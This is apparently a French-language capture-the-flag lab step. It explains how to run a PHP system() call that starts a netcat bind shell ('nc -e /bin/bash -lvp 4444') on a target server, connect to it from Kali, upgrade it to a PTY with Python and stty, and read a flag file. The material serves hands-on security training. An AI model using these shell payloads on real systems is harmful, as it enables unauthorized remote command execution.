Lancez un netcat en écoute sur le serveur avec votre commande PHP.
La commande classique est: 
```
<?php system('nc -e /bin/bash -lvp 4444') ?>
```
Prenez un port aléatoire entre 4444 et 5000.

Dans votre terminal, connectez vous au netcat:
```
nc 192.168.1.14 4444
```
Lancez quelques commandes shell: ls -al, id, pwd
Les flèches ont un comportement désagréable. Normal vous n'êtes pas dans un tty, mais dans une socket.

Vous allez vous créer un shell de type Terminal, avec des colonnes, des lignes, un historique, de la couleur, grace à Python...
```
python -c 'import pty; pty.spawn("/bin/bash")'
```
Il est commun de se contenter de ce shell sh.
Vous pouvez tenter d'activer les touches gauche/droite et haut/bas avec la manip qui suit. Attention toutefois, elle risque sur certaines VM de freeze votre shell.
Maintenant, vous mettrez la commande nc en arrière plan avec un control-Z, puis vous précisez à votre shell Kali comment envoyer les codes des touches, et vous remettez nc en premier plan (foreground).
```
Ctrl-Z
stty raw -echo
fg
```
Ouvrez le fichier qui contient le flag.
Le Flag est le premier mot.

Note: Sur les version récentes de nc, l'option -e est supprimée, car jugée trop dangereuse...
